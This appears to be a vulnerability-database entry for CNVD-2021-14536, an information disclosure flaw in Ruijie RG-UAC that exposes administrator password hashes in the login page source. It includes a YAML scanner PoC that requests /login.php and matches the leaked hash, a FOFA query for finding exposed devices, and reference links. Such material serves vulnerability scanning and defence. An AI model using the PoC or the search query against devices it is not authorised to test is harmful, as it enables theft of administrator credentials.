---
title: 'CNVD-2021-14536: Ruijie RG-UAC Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ruijie
product: Ruijie RG-UAC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-14536.yaml
biupoc_url: https://poc.biu.life/ti/Md1T6YjgBAfBv0YVYvJmYAo8yeFBjvJBaoeUGln7fzN36Mat9ean-QPC9vmV3EZapNvjwNHo9aBCiApfHCSxNutza-Pjt9sFjYER6Mc
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-14536.yaml
- https://s4e.io/tools/ruijie-rg-uac-unified-internet-behavior-management-audit-system-information-disclosure-cnvd-2021-14536
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-14536.yaml
- https://github.com/emadshanab/goby-poc6/blob/master/Ruijie-RG-UAC-Information-Disclosure-CNVD-2021-14536.json
- https://askding.github.io/Kali/Exploit/Ruijie-RG-UAC.html
- https://zhuanlan.zhihu.com/p/355484418
- https://www.cnblogs.com/gloves7/p/17613158.html
- https://blog.aabyss.cn/post-117.html
- https://www.cnblogs.com/lcxblogs/p/14502101.html
- https://www.youxia.org/%E9%94%90%E6%8D%B7rg-uac%E7%BB%9F%E4%B8%80%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9Ecnvd-2021-145/
- https://github.com/S1xHcL/CNVD-2021-14536/blob/master/RG_UAC_admin_passwd.py
- https://axingde.github.io/2021/04/05/%E9%94%90%E6%8D%B7RG-UAC%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2021-14536/
- https://peiqi.wgpsec.org/wiki/iot/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%20RG-UAC%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%20CNVD-2021-14536.html
---

# CNVD-2021-14536: Ruijie RG-UAC Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Md1T6YjgBAfBv0YVYvJmYAo8yeFBjvJBaoeUGln7fzN36Mat9ean-QPC9vmV3EZapNvjwNHo9aBCiApfHCSxNutza-Pjt9sFjYER6Mc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie RG-UAC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruijie RG-UAC Unified Internet Behavior Management Audit System is susceptible to information disclosure. Attackers could obtain user accounts and passwords by reviewing the source code of web pages, resulting in the leakage of administrator user authentication information.fofa: title="RG-UAC登录页面"

## PoC

```yaml
id: CNVD-2021-14536

info:
  name: Ruijie RG-UAC Information Disclosure
  author: jweny,daffainfo
  severity: high
  verified: true
  description: |-
    Ruijie RG-UAC Unified Internet Behavior Management Audit System is susceptible to information disclosure. Attackers could obtain user accounts and passwords by reviewing the source code of web pages, resulting in the leakage of administrator user authentication information.
    fofa: title="RG-UAC登录页面"
  reference:
    - https://www.adminxe.com/2163.html
    - https://www.cnvd.org.cn/flaw/show/CNVD-2021-14536
  tags: ruijie,cnvd,cnvd2021,disclosure
  created: 2021/10/23

rules:
  r0:
    request:
      method: GET
      path: /login.php
    expression: response.status == 200 && response.body.bcontains(b"get_dkey_passwd") && "\"password\":\"[a-f0-9]{32}\"".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2021-14536-ruijie-rg-uac-information-disclosure.yaml`](../../pocs/2025/2025_cnvd-2021-14536-ruijie-rg-uac-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-14536.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-14536.yaml
- https://s4e.io/tools/ruijie-rg-uac-unified-internet-behavior-management-audit-system-information-disclosure-cnvd-2021-14536
- https://github.com/daffainfo/my-nuclei-templates/blob/main/CNVD-2021-14536.yaml
- https://github.com/emadshanab/goby-poc6/blob/master/Ruijie-RG-UAC-Information-Disclosure-CNVD-2021-14536.json
- https://askding.github.io/Kali/Exploit/Ruijie-RG-UAC.html
- https://zhuanlan.zhihu.com/p/355484418
- https://www.cnblogs.com/gloves7/p/17613158.html
- https://blog.aabyss.cn/post-117.html
- https://www.cnblogs.com/lcxblogs/p/14502101.html
- https://www.youxia.org/%E9%94%90%E6%8D%B7rg-uac%E7%BB%9F%E4%B8%80%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9Ecnvd-2021-145/
- https://github.com/S1xHcL/CNVD-2021-14536/blob/master/RG_UAC_admin_passwd.py
- https://axingde.github.io/2021/04/05/%E9%94%90%E6%8D%B7RG-UAC%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2021-14536/
- https://peiqi.wgpsec.org/wiki/iot/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%20RG-UAC%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%20CNVD-2021-14536.html
